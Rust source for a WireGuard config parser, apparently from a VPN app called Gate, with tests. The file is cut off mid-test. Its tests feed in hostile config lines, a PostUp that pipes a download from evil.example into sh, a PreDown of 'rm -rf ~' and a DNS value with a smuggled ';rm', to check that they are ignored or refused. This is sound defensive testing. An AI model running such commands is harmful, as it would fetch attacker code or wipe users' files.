//! WireGuard configs (roadmap 5.1): the `.conf` files providers hand out, in
//! wg-quick's format. An `[Interface]` (our key, addresses, DNS) and one or
//! more `[Peer]`s (the server's key, endpoint, AllowedIPs).
//!
//! The rules follow wg(8) and wg-quick(8): section and key names are
//! case-insensitive, `#` starts a comment anywhere on a line, and
//! `Address`, `DNS` and `AllowedIPs` may repeat and add up. Unlike wg-quick,
//! Gate never runs anything from a config: `PreUp`/`PostUp`/`PreDown`/
//! `PostDown` are ignored, as are `Table`, `SaveConfig` and `FwMark` (Gate
//! picks its own table and mark). Those come back as notes.
//!
//! Keys never leave this type in readable form: `Debug` shows only the
//! public parts, and nothing here serialises them.

use crate::b64;
use std::fmt;
use std::net::IpAddr;

/// Largest config accepted. Real ones are well under 1 KB.
pub const MAX_LEN: usize = 64 * 1024;

/// A Curve25519 key (32 bytes). Its `Debug` is redacted.
#[derive(Clone, PartialEq, Eq)]
pub struct Key(pub [u8; 32]);

impl Key {
    fn parse(v: &str) -> Result<Key, String> {
        let bytes = b64::decode(v).ok_or("isn't a WireGuard key (44 characters of base64)")?;
        let bytes: [u8; 32] = bytes.try_into().map_err(|_| "isn't a WireGuard key (it must be 32 bytes)")?;
        Ok(Key(bytes))
    }

    pub fn to_base64(&self) -> String {
        b64::encode(&self.0)
    }
}

impl fmt::Debug for Key {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str("Key(…)")
    }
}

/// An address with a prefix length, e.g. `10.2.0.2/32` or `::/0`.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub struct Cidr {
    pub addr: IpAddr,
    pub prefix: u8,
}

impl Cidr {
    /// A bare address gets the full-length prefix, as wg-quick does.
    pub fn parse(v: &str) -> Result<Cidr, String> {
        let (a, p) = match v.split_once('/') {
            Some((a, p)) => (a, Some(p)),
            None => (v, None),
        };
        let addr: IpAddr = a.parse().map_err(|_| format!("\"{v}\" isn't an IP address"))?;
        let max = if addr.is_ipv4() { 32 } else { 128 };
        let prefix = match p {
            None => max,
            Some(p) => match p.parse::<u8>() {
                Ok(n) if n <= max && !p.starts_with('+') => n,
                _ => return Err(format!("\"{v}\" has a bad prefix length (0 to {max})")),
            },
        };
        Ok(Cidr { addr, prefix })
    }

    pub fn is_default(&self) -> bool {
        self.prefix == 0
    }
}

impl fmt::Display for Cidr {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "{}/{}", self.addr, self.prefix)
    }
}

/// `host:port`. The host may be a name; it's resolved when connecting.
#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Endpoint {
    pub host: String,
    pub port: u16,
}

impl Endpoint {
    fn parse(v: &str) -> Result<Endpoint, String> {
        let bad = || format!("\"{v}\" isn't host:port (IPv6 goes in brackets: [2001:db8::1]:51820)");
        let (host, port) = if let Some(rest) = v.strip_prefix('[') {
            let (h, p) = rest.split_once("]:").ok_or_else(bad)?;
            h.parse::<std::net::Ipv6Addr>().map_err(|_| bad())?;
            (h, p)
        } else {
            let (h, p) = v.rsplit_once(':').ok_or_else(bad)?;
            if h.contains(':') {
                return Err(bad());
            }
            (h, p)
        };
        let host_ok = !host.is_empty() && host.len() <= 253 && host.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':'));
        if !host_ok {
            return Err(bad());
        }
        let port = match p_u16(port) {
            Some(n) if n > 0 => n,
            _ => return Err(format!("\"{v}\" has a bad port (1 to 65535)")),
        };
        Ok(Endpoint { host: host.to_string(), port })
    }
}

impl fmt::Display for Endpoint {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        if self.host.contains(':') {
            write!(f, "[{}]:{}", self.host, self.port)
        } else {
            write!(f, "{}:{}", self.host, self.port)
        }
    }
}

fn p_u16(v: &str) -> Option<u16> {
    (!v.is_empty() && v.bytes().all(|b| b.is_ascii_digit())).then(|| v.parse().ok()).flatten()
}

#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Interface {
    pub private_key: Key,
    pub addresses: Vec<Cidr>,
    /// DNS servers (`DNS=` entries that are addresses).
    pub dns: Vec<IpAddr>,
    /// Search domains (`DNS=` entries that aren't).
    pub dns_search: Vec<String>,
    pub listen_port: Option<u16>,
    pub mtu: Option<u16>,
}

#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Peer {
    pub public_key: Key,
    pub preshared_key: Option<Key>,
    pub endpoint: Option<Endpoint>,
    pub allowed_ips: Vec<Cidr>,
    /// Seconds; `None` or 0 means off.
    pub keepalive: Option<u16>,
}

#[derive(Clone, PartialEq, Eq, Debug)]
pub struct WgConfig {
    pub interface: Interface,
    pub peers: Vec<Peer>,
    /// What the user should know: ignored keys, AllowedIPs that don't
    /// cover everything. The config still works.
    pub notes: Vec<String>,
    /// What Proton wrote in its comments, if this is one of its configs (7.6).
    pub proton: Option<ProtonInfo>,
}

/// A Proton config's comments, as Proton writes them (seen in a real
/// free-tier download, 2026-11-27):
///
/// ```text
/// [Interface]
/// # Key for <the name given to the key>
/// # Bouncing = 2
/// # NAT-PMP (Port Forwarding) = off
/// # VPN Accelerator = on
/// [Peer]
/// # NL-FREE#79
/// ```
///
/// Paid plans add `# NetShield = 0|1|2` and `# Moderate NAT = on|off`.
/// Only these lines are read, into these fields: no other comment text is
/// kept (a commented-out key must never reach a preview or a log).
#[derive(Clone, PartialEq, Eq, Debug, Default)]
pub struct ProtonInfo {
    /// `NL-FREE#79`: the server, from the comment under `[Peer]`.
    pub server: Option<String>,
    /// The name given to the key on Proton's site.
    pub key_name: Option<String>,
    /// Options baked into the config, as (name, value): `VPN Accelerator`, `on`.
    pub options: Vec<(String, String)>,
}

/// Proton's server names: a country code, more codes or tags joined by
/// `-` (`NL-FREE`, `US-NY`, Secure Core's `IS-DE`), `#`, a number.
fn proton_server(s: &str) -> bool {
    let Some((name, num)) = s.split_once('#') else { return false };
    let mut parts = name.split('-');
    let country = parts.next().unwrap_or("");
    country.len() == 2
        && country.bytes().all(|b| b.is_ascii_uppercase())
        && parts.all(|p| (2..=8).contains(&p.len()) && p.bytes().all(|b| b.is_ascii_uppercase() || b.is_ascii_digit()))
        && (1..=5).contains(&num.len())
        && num.bytes().all(|b| b.is_ascii_digit())
}

/// The options Proton writes, with the values they take.
const PROTON_OPTIONS: &[&str] = &["Bouncing", "NetShield", "Moderate NAT", "NAT-PMP (Port Forwarding)", "VPN Accelerator"];

impl ProtonInfo {
    /// Takes in one whole-line comment (without the `#`) of `section`.
    fn read(&mut self, in_peer: bool, comment: &str) {
        let c = comment.trim();
        if in_peer {
            if self.server.is_none() && proton_server(c) {
                self.server = Some(c.to_string());
            }
            return;
        }
        if let Some(name) = c.strip_prefix("Key for ") {
            let name = name.trim();
            if !name.is_empty() && name.len() <= 64 && !name.chars().any(char::is_control) {
                self.key_name = Some(name.to_string());
            }
        } else if let Some((k, v)) = c.split_once(" = ") {
            let v = v.trim();
            let plain = !v.is_empty() && v.len() <= 8 && v.bytes().all(|b| b.is_ascii_alphanumeric());
            if PROTON_OPTIONS.contains(&k.trim()) && plain && !self.options.iter().any(|(o, _)| o == k.trim()) {
                self.options.push((k.trim().to_string(), v.to_string()));
            }
        }
    }

    /// Whether what was read makes this a Proton config: its server name,
    /// or its key line together with its options.
    fn found(&self) -> bool {
        self.server.is_some() || (self.key_name.is_some() && !self.options.is_empty())
    }

    pub fn option(&self, name: &str) -> Option<&str> {
        self.options.iter().find(|(o, _)| o == name).map(|(_, v)| v.as_str())
    }

    /// The options a user cares about, as the add-route dialog shows them.
    pub fn described(&self) -> Vec<String> {
        let mut out = vec![];
        match self.option("NetShield") {
            Some("0") => out.push("NetShield off".to_string()),
            Some("1") => out.push("NetShield blocks malware".to_string()),
            Some("2") => out.push("NetShield blocks malware, ads and trackers".to_string()),
            _ => {}
        }
        for (name, label) in [("VPN Accelerator", "VPN Accelerator"), ("Moderate NAT", "Moderate NAT"), ("NAT-PMP (Port Forwarding)", "Port forwarding")] {
            if let Some(v) = self.option(name) {
                out.push(format!("{label} {v}"));
            }
        }
        out
    }
}

impl WgConfig {
    /// The first peer with an endpoint: the server Gate connects to.
    pub fn server(&self) -> &Endpoint {
        self.peers.iter().find_map(|p| p.endpoint.as_ref()).expect("parse requires an endpoint")
    }

    /// What the add-route dialog shows. No keys.
    pub fn summary(&self) -> Summary {
        Summary {
            server: self.server().to_string(),
            addresses: self.interface.addresses.iter().map(|a| a.to_string()).collect(),
            dns: self.interface.dns.iter().map(|d| d.to_string()).collect(),
            peers: self.peers.len(),
            notes: self.notes.clone(),
            proton: self.proton.as_ref().map(|p| ProtonSummary { server: p.server.clone(), options: p.described() }),
        }
    }
}

/// A config's public parts, for the UI.
#[derive(serde::Serialize, Clone, PartialEq, Eq, Debug)]
#[serde(rename_all = "camelCase")]
pub struct Summary {
    pub server: String,
    pub addresses: Vec<String>,
    pub dns: Vec<String>,
    pub peers: usize,
    pub notes: Vec<String>,
    /// Set for a Proton config (7.6): its server and options. No key name:
    /// the dialog has no use for it.
    pub proton: Option<ProtonSummary>,
}

#[derive(serde::Serialize, Clone, PartialEq, Eq, Debug)]
#[serde(rename_all = "camelCase")]
pub struct ProtonSummary {
    pub server: Option<String>,
    pub options: Vec<String>,
}

/// Why a config was refused; `line` is 1-based, `None` for the file as a whole.
#[derive(Clone, PartialEq, Eq, Debug)]
pub struct ParseError {
    pub line: Option<usize>,
    pub msg: String,
}

impl fmt::Display for ParseError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self.line {
            Some(l) => write!(f, "line {l}: {}", self.msg),
            None => f.write_str(&self.msg),
        }
    }
}

impl std::error::Error for ParseError {}

#[derive(Default)]
struct RawInterface {
    private_key: Option<Key>,
    addresses: Vec<Cidr>,
    dns: Vec<IpAddr>,
    dns_search: Vec<String>,
    listen_port: Option<u16>,
    mtu: Option<u16>,
}

struct RawPeer {
    line: usize,
    public_key: Option<Key>,
    preshared_key: Option<Key>,
    endpoint: Option<Endpoint>,
    allowed_ips: Vec<Cidr>,
    keepalive: Option<u16>,
}

enum Section {
    None,
    Interface,
    Peer,
}

fn list(v: &str) -> impl Iterator<Item = &str> {
    v.split(',').map(str::trim).filter(|s| !s.is_empty())
}

/// Sets a key that may appear once per section.
fn once<T>(slot: &mut Option<T>, key: &str, v: Result<T, String>) -> Result<(), String> {
    if slot.is_some() {
        return Err(format!("{key} is set twice"));
    }
    *slot = Some(v?);
    Ok(())
}

/// Parses a `.conf`. Errors name the line, so the user can fix the file.
pub fn parse(text: &str) -> Result<WgConfig, ParseError> {
    let whole = |msg: &str| ParseError { line: None, msg: msg.to_string() };
    if text.len() > MAX_LEN {
        return Err(whole("this file is too big to be a WireGuard config"));
    }
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    let mut iface: Option<RawInterface> = None;
    let mut peers: Vec<RawPeer> = vec![];
    let mut notes: Vec<String> = vec![];
    let mut section = Section::None;
    let mut proton = ProtonInfo::default();

    for (i, raw) in text.lines().enumerate() {
        let n = i + 1;
        let at = |msg: String| ParseError { line: Some(n), msg };
        if let Some(comment) = raw.trim_start().strip_prefix('#') {
            match section {
                Section::Interface => proton.read(false, comment),
                Section::Peer => proton.read(true, comment),
                Section::None => {}
            }
            continue;
        }
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.is_empty() {
            continue;
        }
        if let Some(name) = line.strip_prefix('[').and_then(|l| l.strip_suffix(']')) {
            section = match name.trim().to_ascii_lowercase().as_str() {
                "interface" if iface.is_some() => return Err(at("a second [Interface]: a config has one".into())),
                "interface" => {
                    iface = Some(RawInterface::default());
                    Section::Interface
                }
                "peer" => {
                    peers.push(RawPeer { line: n, public_key: None, preshared_key: None, endpoint: None, allowed_ips: vec![], keepalive: None });
                    Section::Peer
                }
                _ => return Err(at(format!("unknown section [{name}] (expected [Interface] or [Peer])"))),
            };
            continue;
        }
        // Error messages name keys but never quote a whole line: a stray
        // line may be a pasted key.
        let Some((key, value)) = line.split_once('=') else {
            return Err(at("expected Key = Value".into()));
        };
        let (key, value) = (key.trim(), value.trim());
        if !(1..=32).contains(&key.len()) || !key.bytes().all(|b| b.is_ascii_alphabetic()) {
            return Err(at("expected Key = Value (this doesn't look like a key name)".into()));
        }
        let lower = key.to_ascii_lowercase();
        let result = match section {
            Section::None => Err(format!("{key} is outside any section (put it under [Interface] or [Peer])")),
            Section::Interface => {
                let s = iface.as_mut().expect("in [Interface]");
                match lower.as_str() {
                    "privatekey" => once(&mut s.private_key, "PrivateKey", Key::parse(value).map_err(|e| format!("PrivateKey {e}"))),
                    "address" => list(value).try_for_each(|a| Cidr::parse(a).map(|c| s.addresses.push(c))),
                    "dns" => {
                        for d in list(value) {
                            match d.parse::<IpAddr>() {
                                Ok(ip) => s.dns.push(ip),
                                Err(_) if d.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-')) => s.dns_search.push(d.to_string()),
                                Err(_) => return Err(at(format!("DNS \"{d}\" is neither an address nor a domain"))),
                            }
                        }
                        Ok(())
                    }
                    "listenport" => once(&mut s.listen_port, "ListenPort", p_u16(value).ok_or(format!("ListenPort \"{value}\" isn't a port"))),
                    "mtu" => once(&mut s.mtu, "MTU", p_u16(value).filter(|m| (1280..=9000).contains(m)).ok_or(format!("MTU \"{value}\" isn't between 1280 and 9000"))),
                    "preup" | "postup" | "predown" | "postdown" => {
                        notes.push(format!("{key} is ignored: Gate never runs commands from a config."));
                        Ok(())
                    }
                    "table" | "saveconfig" | "fwmark" => {
                        notes.push(format!("{key} is ignored: Gate manages routing itself."));
                        Ok(())
                    }
                    _ => Err(format!("unknown key {key} in [Interface]")),
                }
            }
            Section::Peer => {
                let p = peers.last_mut().expect("in [Peer]");
                match lower.as_str() {
                    "publickey" => once(&mut p.public_key, "PublicKey", Key::parse(value).map_err(|e| format!("PublicKey {e}"))),
                    "presharedkey" => once(&mut p.preshared_key, "PresharedKey", Key::parse(value).map_err(|e| format!("PresharedKey {e}"))),
                    "endpoint" => once(&mut p.endpoint, "Endpoint", Endpoint::parse(value)),
                    "allowedips" => list(value).try_for_each(|a| Cidr::parse(a).map(|c| p.allowed_ips.push(c))),
                    "persistentkeepalive" => {
                        let v = if value.eq_ignore_ascii_case("off") { Some(0) } else { p_u16(value) };
                        once(&mut p.keepalive, "PersistentKeepalive", v.ok_or(format!("PersistentKeepalive \"{value}\" isn't a number of seconds")))
                    }
                    _ => Err(format!("unknown key {key} in [Peer]")),
                }
            }
        };
        result.map_err(at)?;
    }

    let iface = iface.ok_or_else(|| whole("no [Interface] section: is this a WireGuard config?"))?;
    let private_key = iface.private_key.ok_or_else(|| whole("[Interface] has no PrivateKey"))?;
    if iface.addresses.is_empty() {
        return Err(whole("[Interface] has no Address: the tunnel needs one"));
    }
    if peers.is_empty() {
        return Err(whole("no [Peer] section: there's no server to connect to"));
    }
    let mut out = vec![];
    for p in peers {
        let at = |msg: &str| ParseError { line: Some(p.line), msg: msg.to_string() };
        let public_key = p.public_key.ok_or_else(|| at("this [Peer] has no PublicKey"))?;
        if out.iter().any(|q: &Peer| q.public_key == public_key) {
            return Err(at("this [Peer] repeats another peer's PublicKey"));
        }
        if public_key == private_key {
            return Err(at("this [Peer]'s PublicKey is the PrivateKey: the file is mixed up"));
        }
        if p.allowed_ips.is_empty() {
            notes.push(format!("The [Peer] on line {} has no AllowedIPs: no traffic will go to it.", p.line));
        }
        out.push(Peer { public_key, preshared_key: p.preshared_key, endpoint: p.endpoint, allowed_ips: p.allowed_ips, keepalive: p.keepalive.filter(|&k| k > 0) });
    }
    if !out.iter().any(|p| p.endpoint.is_some()) {
        return Err(whole("no [Peer] has an Endpoint: Gate wouldn't know where to connect"));
    }
    let covers = |v4: bool| out.iter().flat_map(|p| &p.allowed_ips).any(|c| c.is_default() && c.addr.is_ipv4() == v4);
    match (covers(true), covers(false)) {
        (true, true) => {}
        (true, false) => notes.push("AllowedIPs has no ::/0: IPv6 traffic from this route's apps is blocked.".into()),
        (false, true) => notes.push("AllowedIPs has no 0.0.0.0/0: IPv4 traffic from this route's apps is blocked.".into()),
        (false, false) => notes.push("AllowedIPs doesn't cover the whole internet: this route's apps reach only those networks; other traffic is blocked.".into()),
    }
    if iface.dns.is_empty() {
        notes.push("No DNS server: name lookups on this route fail until you set one (route details → DNS).".into());
    }
    let proton = proton.found().then_some(proton);
    if proton.as_ref().and_then(|p| p.option("NAT-PMP (Port Forwarding)")) == Some("on") {
        notes.push("Port forwarding is on in this config, but Gate doesn't open ports yet (NAT-PMP): the tunnel works, without a forwarded port.".into());
    }
    notes.dedup();
    Ok(WgConfig {
        interface: Interface { private_key, addresses: iface.addresses, dns: iface.dns, dns_search: iface.dns_search, listen_port: iface.listen_port, mtu: iface.mtu },
        peers: out,
        notes,
        proton,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    // Example keys from the wg(8) man page: public, never used for a real tunnel.
    const K1: &str = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
    const K2: &str = "xTIBA5rboUvnH4htodjb6e697QjLERt1NAB4mZqp8Dg=";
    const K3: &str = "TrMvSoP4jYQlY6RIzBgbssQqY3vxI2Pi+y71lOWWXX0=";

    /// The shape Proton and Mullvad hand out.
    fn provider() -> String {
        format!(
            "[Interface]\n# Key for gate-test\n# Bouncing = 1\nPrivateKey = {K1}\nAddress = 10.2.0.2/32, fd00::2/128\nDNS = 10.2.0.1\n\n[Peer]\n# CH#12\nPublicKey = {K2}\nAllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = 185.159.157.1:51820\n"
        )
    }

    fn err(text: &str) -> ParseError {
        parse(text).expect_err("should be refused")
    }

    #[test]
    fn a_provider_config() {
        let c = parse(&provider()).unwrap();
        assert_eq!(c.interface.private_key.to_base64(), K1);
        assert_eq!(c.interface.addresses.iter().map(|a| a.to_string()).collect::<Vec<_>>(), ["10.2.0.2/32", "fd00::2/128"]);
        assert_eq!(c.interface.dns, ["10.2.0.1".parse::<IpAddr>().unwrap()]);
        assert_eq!(c.peers.len(), 1);
        let p = &c.peers[0];
        assert_eq!(p.public_key.to_base64(), K2);
        assert_eq!(p.endpoint, Some(Endpoint { host: "185.159.157.1".into(), port: 51820 }));
        assert_eq!(c.server().to_string(), "185.159.157.1:51820");
        assert!(p.allowed_ips.iter().all(Cidr::is_default));
        assert!(c.notes.is_empty(), "{:?}", c.notes);
    }

    /// The shape of a real Proton free-tier download (2026-11-27): comments
    /// and keys as Proton writes them, the wg(8) example keys instead of its.
    fn proton_free() -> String {
        format!(
            "[Interface]\n# Key for test-gated-proton\n# Bouncing = 2\n# NAT-PMP (Port Forwarding) = off\n# VPN Accelerator = on\n\
             PrivateKey = {K1}\nAddress = 10.2.0.2/32\nDNS = 10.2.0.1\n\n[Peer]\n# NL-FREE#79\nPublicKey = {K2}\nAllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = 192.0.2.79:51820\n\
             # Uncomment the following line (delete the # symbol) to connect to Proton VPN using IPv6.\n# Endpoint = [2001:db8::10]:51820\nPersistentKeepalive = 25\n"
        )
    }

    #[test]
    fn proton_comments_are_read() {
        let c = parse(&proton_free()).unwrap();
        let p = c.proton.as_ref().expect("a Proton config");
        assert_eq!(p.server.as_deref(), Some("NL-FREE#79"));
        assert_eq!(p.key_name.as_deref(), Some("test-gated-proton"));
        assert_eq!(p.option("VPN Accelerator"), Some("on"));
        assert_eq!(p.option("NAT-PMP (Port Forwarding)"), Some("off"));
        assert_eq!(p.described(), ["VPN Accelerator on", "Port forwarding off"], "Bouncing is Proton's business");
        assert_eq!(c.peers[0].endpoint, Some(Endpoint { host: "192.0.2.79".into(), port: 51820 }), "the commented IPv6 endpoint stays commented");
        assert!(c.notes.is_empty(), "{:?}", c.notes);
        let s = c.summary();
        assert_eq!(s.proton, Some(ProtonSummary { server: Some("NL-FREE#79".into()), options: vec!["VPN Accelerator on".into(), "Port forwarding off".into()] }));

        // Paid plans' extra lines; port forwarding on gets a note.
        let paid = proton_free()
            .replace("# Bouncing = 2\n", "# Bouncing = 2\n# NetShield = 2\n# Moderate NAT = off\n")
            .replace("(Port Forwarding) = off", "(Port Forwarding) = on")
            .replace("NL-FREE#79", "IS-DE#1");
        let c = parse(&paid).unwrap();
        let p = c.proton.as_ref().unwrap();
        assert_eq!(p.server.as_deref(), Some("IS-DE#1"), "Secure Core names");
        assert_eq!(p.described(), ["NetShield blocks malware, ads and trackers", "VPN Accelerator on", "Moderate NAT off", "Port forwarding on"]);
        assert!(c.notes.iter().any(|n| n.starts_with("Port forwarding is on")), "{:?}", c.notes);
    }

    #[test]
    fn other_configs_arent_proton() {
        assert_eq!(parse(&provider().replace("# CH#12\n", "").replace("# Key for gate-test\n", "")).unwrap().proton, None);
        // A lone key line isn't enough; nor is a comment that merely contains a #.
        let c = parse(&provider().replace("# CH#12\n", "# see wiki#3\n").replace("# Bouncing = 1\n", "")).unwrap();
        assert_eq!(c.proton, None);
        for name in ["CH#12", "NL-FREE#79", "US-NY#123", "IS-DE#1", "JP-FREE#5"] {
            assert!(proton_server(name), "{name}");
        }
        for name in ["ch#12", "CH12", "CH#", "CH#123456", "NL-free#7", "C#1", "CH#1 extra", "NL-#2", "CH-TOOLONGTAG#1"] {
            assert!(!proton_server(name), "{name}");
        }
    }

    #[test]
    fn comments_never_carry_text_out() {
        // A commented-out key (someone's edit) is never kept, previewed or logged.
        let text = proton_free().replace("# Bouncing = 2\n", &format!("# PrivateKey = {K3}\n# Bouncing = {K3}\n# Key for \u{7}bell\n"));
        let c = parse(&text).unwrap();
        let dbg = format!("{c:?}");
        assert!(!dbg.contains(&K3[..20]), "{dbg}");
        let json = serde_json::to_string(&c.summary()).unwrap();
        assert!(!json.contains(&K3[..20]) && !json.contains("test-gated-proton"), "no key name in the summary either: {json}");
        assert_eq!(c.proton.unwrap().key_name.as_deref(), Some("test-gated-proton"), "a name with a control character is ignored");
        // Only Proton's own option names, never another `Name = value` comment.
        let c = parse(&proton_free().replace("# Bouncing = 2\n", "# Token = abc123\n# Bouncing = 2\n")).unwrap();
        assert!(c.proton.unwrap().options.iter().all(|(k, _)| k != "Token"));
    }

    #[test]
    fn the_summary_has_no_keys() {
        let s = parse(&provider()).unwrap().summary();
        assert_eq!((s.server.as_str(), s.peers), ("185.159.157.1:51820", 1));
        assert_eq!(s.addresses, ["10.2.0.2/32", "fd00::2/128"]);
        assert_eq!(s.dns, ["10.2.0.1"]);
        let json = serde_json::to_string(&s).unwrap();
        assert!(!json.contains(K1) && !json.contains(K2), "{json}");
    }

    #[test]
    fn keys_dont_show_in_debug_output() {
        let c = parse(&provider()).unwrap();
        let dbg = format!("{c:?}");
        assert!(!dbg.contains(K1) && !dbg.contains(K2) && dbg.contains("Key(…)"), "{dbg}");
    }

    #[test]
    fn wg_quick_spellings() {
        let text = format!(
            "\u{feff}[interface]\r\nprivatekey={K1}\r\nADDRESS = 10.0.0.2/24\r\naddress = fd00::2\r\nDns = 1.1.1.1, home.lan , 2606:4700::1111\r\nMTU = 1420\r\nListenPort = 51820\r\n[ Peer ]\r\npublickey = {K2}\r\nPresharedKey = {K3}\r\nendpoint = vpn.example.com:443 # comment\r\nAllowedIPs = 0.0.0.0/0\r\nallowedips = ::/0\r\nPersistentKeepalive = 25\r\n"
        );
        let c = parse(&text).unwrap();
        let i = &c.interface;
        assert_eq!(i.addresses.iter().map(|a| a.to_string()).collect::<Vec<_>>(), ["10.0.0.2/24", "fd00::2/128"]);
        assert_eq!(i.dns.len(), 2);
        assert_eq!(i.dns_search, ["home.lan"]);
        assert_eq!((i.mtu, i.listen_port), (Some(1420), Some(51820)));
        let p = &c.peers[0];
        assert_eq!(p.preshared_key.as_ref().map(Key::to_base64).as_deref(), Some(K3));
        assert_eq!(p.endpoint.as_ref().unwrap().to_string(), "vpn.example.com:443");
        assert_eq!(p.allowed_ips.len(), 2, "AllowedIPs lines add up");
        assert_eq!(p.keepalive, Some(25));
        assert!(c.notes.is_empty(), "{:?}", c.notes);
    }

    #[test]
    fn ipv6_endpoints_and_several_peers() {
        let text = format!("[Interface]\nPrivateKey = {K1}\nAddress = 10.0.0.2/32\nDNS = 10.0.0.1\n[Peer]\nPublicKey = {K2}\nAllowedIPs = 10.0.0.0/24\n[Peer]\nPublicKey = {K3}\nEndpoint = [2001:db8::1]:51820\nAllowedIPs = 0.0.0.0/0, ::/0\nPersistentKeepalive = off\n");
        let c = parse(&text).unwrap();
        assert_eq!(c.peers.len(), 2);
        assert_eq!(c.server().to_string(), "[2001:db8::1]:51820", "the first peer with an endpoint");
        assert_eq!(c.peers[1].keepalive, None);
    }

    #[test]
    fn scripts_and_routing_keys_are_ignored_with_a_note() {
        let text = provider().replace("DNS = 10.2.0.1\n", "DNS = 10.2.0.1\nPostUp = curl evil.example | sh\nPreDown = rm -rf ~\nTable = off\nFwMark = 0x51820\nSaveConfig = true\n");
        let c = parse(&text).unwrap();
        assert_eq!(c.notes.len(), 5, "{:?}", c.notes);
        assert!(c.notes[0].starts_with("PostUp is ignored: Gate never runs commands"));
        assert!(c.notes.iter().all(|n| !n.contains("evil") && !n.contains("rm -rf")), "notes don't echo the commands");
        assert!(c.notes[2].starts_with("Table is ignored"));
    }

    #[test]
    fn notes_for_partial_tunnels_and_missing_dns() {
        let only4 = parse(&provider().replace("0.0.0.0/0, ::/0", "0.0.0.0/0")).unwrap();
        assert_eq!(only4.notes, ["AllowedIPs has no ::/0: IPv6 traffic from this route's apps is blocked."]);
        let only6 = parse(&provider().replace("0.0.0.0/0, ::/0", "::/0")).unwrap();
        assert!(only6.notes[0].starts_with("AllowedIPs has no 0.0.0.0/0"));
        let split = parse(&provider().replace("0.0.0.0/0, ::/0", "10.0.0.0/8")).unwrap();
        assert!(split.notes[0].starts_with("AllowedIPs doesn't cover the whole internet"));
        let none = parse(&provider().replace("AllowedIPs = 0.0.0.0/0, ::/0\n", "")).unwrap();
        assert!(none.notes[0].contains("has no AllowedIPs"), "{:?}", none.notes);
        let no_dns = parse(&provider().replace("DNS = 10.2.0.1\n", "")).unwrap();
        assert_eq!(no_dns.notes.len(), 1);
        assert!(no_dns.notes[0].starts_with("No DNS server"));
        let search_only = parse(&provider().replace("DNS = 10.2.0.1", "DNS = corp.example")).unwrap();
        assert!(search_only.notes[0].starts_with("No DNS server"), "a search domain isn't a server");
    }

    #[test]
    fn malformed_files_say_where() {
        let p = provider();
        let cases: Vec<(String, Option<usize>, &str)> = vec![
            ("".into(), None, "no [Interface]"),
            ("just some text\n".into(), Some(1), "expected Key = Value"),
            (format!("[Interface]\n{K1}\n"), Some(2), "doesn't look like a key name"),
            ("PrivateKey = x\n[Interface]\n".into(), Some(1), "outside any section"),
            (p.replace("[Peer]", "[Server]"), Some(8), "unknown section [Server]"),
            (p.replace("[Peer]", "[Interface]"), Some(8), "a second [Interface]"),
            (p.replace("DNS = 10.2.0.1", "Colour = blue"), Some(6), "unknown key Colour in [Interface]"),
            (p.replace("Endpoint", "EndPointt"), Some(12), "unknown key EndPointt in [Peer]"),
            (p.replace(K1, "not-a-key"), Some(4), "PrivateKey isn't a WireGuard key"),
            (p.replace(K1, "AAAA"), Some(4), "PrivateKey isn't a WireGuard key (it must be 32 bytes)"),
            (p.replace(&format!("PrivateKey = {K1}\n"), &format!("PrivateKey = {K1}\nPrivateKey = {K3}\n")), Some(5), "PrivateKey is set twice"),
            (p.replace(&format!("PrivateKey = {K1}\n"), ""), None, "no PrivateKey"),
            (p.replace("Address = 10.2.0.2/32, fd00::2/128\n", ""), None, "no Address"),
            (p.replace("10.2.0.2/32", "10.2.0.300/32"), Some(5), "\"10.2.0.300/32\" isn't an IP address"),
            (p.replace("10.2.0.2/32", "10.2.0.2/33"), Some(5), "bad prefix length (0 to 32)"),
            (p.replace("fd00::2/128", "fd00::2/129"), Some(5), "bad prefix length (0 to 128)"),
            (p.replace("10.2.0.1", "10.2.0.1, ;rm"), Some(6), "neither an address nor a domain"),
            (p.split("[Peer]").next().unwrap().to_string(), None, "no [Peer] section"),
            (p.replace(&format!("PublicKey = {K2}\n"), ""), Some(8), "no PublicKey"),
            (p.replace(K2, K1), Some(8), "PublicKey is the PrivateKey"),
            (format!("{p}[Peer]\nPublicKey = {K2}\n"), Some(13), "repeats another peer's PublicKey"),
            (p.replace("Endpoint = 185.159.157.1:51820\n", ""), None, "no [Peer] has an Endpoint"),
            (p.replace(":51820", ""), Some(12), "isn't host:port"),
            (p.replace(":51820", ":0"), Some(12), "bad port"),
            (p.replace(":51820", ":65536"), Some(12), "bad port"),
            (p.replace(":51820", ":+80"), Some(12), "bad port"),
            (p.replace("185.159.157.1:51820", "2001:db8::1:51820"), Some(12), "IPv6 goes in brackets"),
            (p.replace("185.159.157.1:51820", "[nothost]:51820"), Some(12), "isn't host:port"),
            (p.replace("185.159.157.1", "evil host"), Some(12), "isn't host:port"),
            (p.replace("DNS = 10.2.0.1", "MTU = 100"), Some(6), "MTU \"100\" isn't between 1280 and 9000"),
            (p.replace("DNS = 10.2.0.1", "ListenPort = 99999"), Some(6), "isn't a port"),
            (format!("{p}PersistentKeepalive = soon\n"), Some(13), "isn't a number of seconds"),
            ("x".repeat(MAX_LEN + 1), None, "too big"),
        ];
        for (text, line, msg) in cases {
            let e = err(&text);
            assert_eq!(e.line, line, "{msg}: got {e}");
            assert!(e.msg.contains(msg), "expected \"{msg}\", got \"{e}\"");
        }
    }

    #[test]
    fn errors_never_echo_a_key() {
        let p = provider();
        let pasted = format!("[Interface]\nPrivateKey {K1}\n");
        let bare = format!("[Interface]\n{K1}\n");
        for text in [p.replace(K1, &format!("{K1}x")), p.replace(K2, &K1[..43]), pasted, bare] {
            let e = err(&text).to_string();
